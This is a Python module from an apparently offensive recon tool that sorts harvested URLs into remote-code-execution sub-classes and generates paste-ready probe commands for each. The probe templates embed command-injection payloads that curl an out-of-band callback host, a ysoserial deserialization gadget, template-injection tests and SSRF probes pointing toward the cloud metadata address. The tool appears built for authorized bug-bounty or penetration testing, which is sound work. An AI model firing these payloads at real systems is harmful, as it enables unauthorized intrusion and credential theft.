"""RCE URL classifier — honest signal routing for gf-rce.txt entries.

Takes real URLs out of recon/ and labels each by sub-class so the
operator probes the right primitive first. Deterministic pattern
match — never a generic "looks like RCE" verdict.

Sub-classes recognized (priority order, strongest-signal first):

    cgi-cmd-inj       /cgi/, /cgi-bin/, .cgi extension — classic
    server-eval       known server-eval params on dynamic extensions
                      (.jsp .php .asp .aspx with ``exec|cmd|shell=``)
    command-injection ``cmd=`` ``exec=`` ``shell=`` on any path
    template-inject   ``template=`` ``view=`` ``theme=`` ``page=``
                      — SSTI + LFI-adjacent, classify explicitly as
                      SSTI only when the server stack is template-y
    deserialization   ``_VIEWSTATE=`` ``view-state=`` ``.ser`` suffix
                      ``j_security_check`` ``jsf`` ``r:0=``
    ssrf-adjacent     ``url=`` ``redirect=`` ``callback=`` ``fetch=``
                      ``image=`` — technically SSRF not RCE; gets
                      demoted because gf-rce false-positives these
    unknown           no signature matched; needs eyeballs

Returns a Classification per URL with:
  sub_class   one of the above
  reason      the specific regex/substring that fired
  probe       a ready-to-paste probe string using {{oob}} placeholder
              (substituted by the handler when a live OOB URL exists)

Pure read-only on inputs — never mutates recon files.
"""

from __future__ import annotations

import re
from dataclasses import dataclass
from pathlib import Path
from urllib.parse import parse_qs, urlparse

from argus.recon_summary import TARGETS_ROOT


# Ordered: first match wins.
_RULES: list[tuple[str, re.Pattern, str]] = [
    # (sub_class, pattern, probe-template; {{oob}} is substituted at
    # render time by the handler if an interactsh session is live)
    ("cgi-cmd-inj",
     re.compile(r"/cgi(-bin)?/|\.cgi(\?|$)", re.I),
     "curl -sS '<URL>&{{param}}=;curl%20http://{{oob}}/' "
     "# cgi path suggests classic CGI stack — swap `tm` for other binaries"),

    ("server-eval",
     re.compile(r"\.(jsp|php|asp|aspx|do|action)\?[^#]*?(?<=[?&])"
                 r"(exec|cmd|shell|eval|run|code|input)=", re.I),
     "curl -sS '<URL-WITH-cmd-REPLACED>=id;curl%20http://{{oob}}/' "
     "# dynamic server extension + eval-shaped param"),

    ("command-injection",
     re.compile(r"[?&](cmd|exec|shell|command|run|argument|arg)=", re.I),
     "curl -sS '<URL-WITH-cmd-REPLACED>=`curl%20http://{{oob}}/`' "
     "# backtick exec test — prefer %0a;id over backtick on windows"),

    ("deserialization",
     re.compile(r"_VIEWSTATE=|view-state=|\.ser(\?|$)|j_security_check|"
                 r"javax\.faces\.ViewState|/jsf/|r:0=|r:1=", re.I),
     "ysoserial.jar <GADGET> 'curl http://{{oob}}/' | base64 -w0 "
     "# then paste into _VIEWSTATE= or equivalent deserialization sink"),

    ("template-inject",
     re.compile(r"[?&](template|view|theme|page|include|file)=", re.I),
     "curl -sS '<URL-WITH-template-REPLACED>={{7*7}}' "
     "# render 49? → Jinja/Twig. {{= 7*7 =}} → EJS. {7*7} → ES6 literal. "
     "Promote only when rendered result confirms the engine."),

    ("ssrf-adjacent",
     re.compile(r"[?&](url|redirect|callback|fetch|image|src|target|"
                 r"endpoint|host)=", re.I),
     "curl -sS '<URL-WITH-url-REPLACED>=http://{{oob}}/' "
     "# ssrf confirm via oob DNS hit — NOT rce yet. Chain via metadata "
     "(169.254.169.254) only if a hit lands."),
]


@dataclass
class Classification:
    url: str
    sub_class: str                  # cgi-cmd-inj, server-eval, etc. or "unknown"
    reason: str                     # substring/pattern that fired
    probe: str                      # probe template (pre-substitution)

    def rendered_probe(self, oob_url: str | None = None) -> str:
        """Substitute {{oob}} with a live payload if available. Leaves
        the placeholder in place when there is none — caller flags it."""
        probe = self.probe.replace("<URL>", self.url)
        # For patterns that match a specific param, also do a substitution
        # so the URL fragment the probe shows is correct.
        parsed = urlparse(self.url)
        params = parse_qs(parsed.query, keep_blank_values=True)
        # First param that falls in a 'shell-ish' bucket — used for
        # <URL-WITH-cmd-REPLACED> style placeholders.
        shell_like = ("cmd", "exec", "shell", "command", "code", "eval")
        template_like = ("template", "view", "theme", "page", "include")
        url_like = ("url", "redirect", "callback", "fetch", "image")

        def _sub(bucket: tuple[str, ...], placeholder: str) -> str:
            nonlocal probe
            picked = next((p for p in params if p.lower() in bucket), None)
            if picked is None and params:
                picked = next(iter(params))
            probe = probe.replace(placeholder,
                                   f"{self.url.split('?')[0]}?{picked}" if picked
                                   else self.url)
            return probe

        if "<URL-WITH-cmd-REPLACED>" in probe:
            _sub(shell_like, "<URL-WITH-cmd-REPLACED>")
        if "<URL-WITH-template-REPLACED>" in probe:
            _sub(template_like, "<URL-WITH-template-REPLACED>")
        if "<URL-WITH-url-REPLACED>" in probe:
            _sub(url_like, "<URL-WITH-url-REPLACED>")
        if "{{param}}" in probe:
            # pick the first param name as a cmd injection target
            first = next(iter(params), "cmd")
            probe = probe.replace("{{param}}", first)
        probe = probe.replace("{{oob}}",
                               oob_url if oob_url else "<OOB-URL-UNSET>")
        return probe


def classify_one(url: str) -> Classification:
    url = url.strip()
    for sub_class, pattern, probe in _RULES:
        m = pattern.search(url)
        if m:
            return Classification(url=url, sub_class=sub_class,
                                   reason=m.group(0), probe=probe)
    return Classification(url=url, sub_class="unknown",
                           reason="no signature matched",
                           probe="# No automated probe — read the URL "
                                  "manually and assign a sub_class.")


def classify_handle(handle: str) -> list[Classification]:
    """Walk targets/<handle>/recon/gf-rce.txt and classify each URL."""
    handle = handle.strip().lower()
    path = TARGETS_ROOT / handle / "recon" / "gf-rce.txt"
    if not path.exists():
        return []
    out: list[Classification] = []
    for line in path.read_text(errors="replace").splitlines():
        line = line.strip()
        if not line:
            continue
        out.append(classify_one(line))
    return out
